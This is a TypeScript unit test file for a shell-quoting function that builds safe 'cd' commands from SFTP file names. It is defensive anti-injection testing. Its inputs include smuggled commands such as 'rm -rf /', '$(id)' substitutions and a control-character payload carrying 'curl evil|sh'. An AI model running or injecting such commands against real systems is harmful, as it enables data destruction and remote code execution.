import { describe, it } from 'node:test'
import assert from 'node:assert/strict'
import { buildCdCommand } from '../src/lib/shellQuote.ts'

// R11 FIX-HI（RV-SEC S-1）：SFTP「cd」按钮把远端文件名打进终端。控制字符不发；其余正确加引号。
describe('buildCdCommand', () => {
  it('普通路径：单引号包住，结尾回车', () => {
    assert.equal(buildCdCommand('/var/log'), "cd -- '/var/log'\r")
  })

  it('空格留在引号内', () => {
    assert.equal(buildCdCommand('/data/my dir'), "cd -- '/data/my dir'\r")
  })

  it("单引号写成 '\\''", () => {
    assert.equal(buildCdCommand("/data/it's"), "cd -- '/data/it'\\''s'\r")
    assert.equal(buildCdCommand("/a'; rm -rf /; echo '"), "cd -- '/a'\\''; rm -rf /; echo '\\'''\r")
  })

  it('$() 反引号 反斜杠 ! 在单引号内是字面量，原样保留', () => {
    assert.equal(buildCdCommand('/a/$(id)'), "cd -- '/a/$(id)'\r")
    assert.equal(buildCdCommand('/a/`id`'), "cd -- '/a/`id`'\r")
    assert.equal(buildCdCommand('/a/\\b!c'), "cd -- '/a/\\b!c'\r")
  })

  it('以 - 开头的名字不会被当成选项', () => {
    assert.equal(buildCdCommand('-x'), "cd -- '-x'\r")
  })

  it('Ctrl-C / Ctrl-U / ESC：拒绝发送', () => {
    assert.equal(buildCdCommand('/x\x03curl evil|sh;#'), null)
    assert.equal(buildCdCommand('/x\x15/etc'), null)
    assert.equal(buildCdCommand('/x\x1b[A'), null)
  })

  it('换行 回车 制表 NUL DEL：拒绝发送', () => {
    for (const ch of ['\n', '\r', '\t', '\0', '\x7f']) {
      assert.equal(buildCdCommand(`/x${ch}y`), null, JSON.stringify(ch))
    }
  })

  it('C1 控制字符（如 U+009B CSI）：拒绝发送；普通中文与 emoji 不受影响', () => {
    assert.equal(buildCdCommand('/x\u009by'), null)
    assert.equal(buildCdCommand('/数据/备份 😀'), "cd -- '/数据/备份 😀'\r")
  })
})
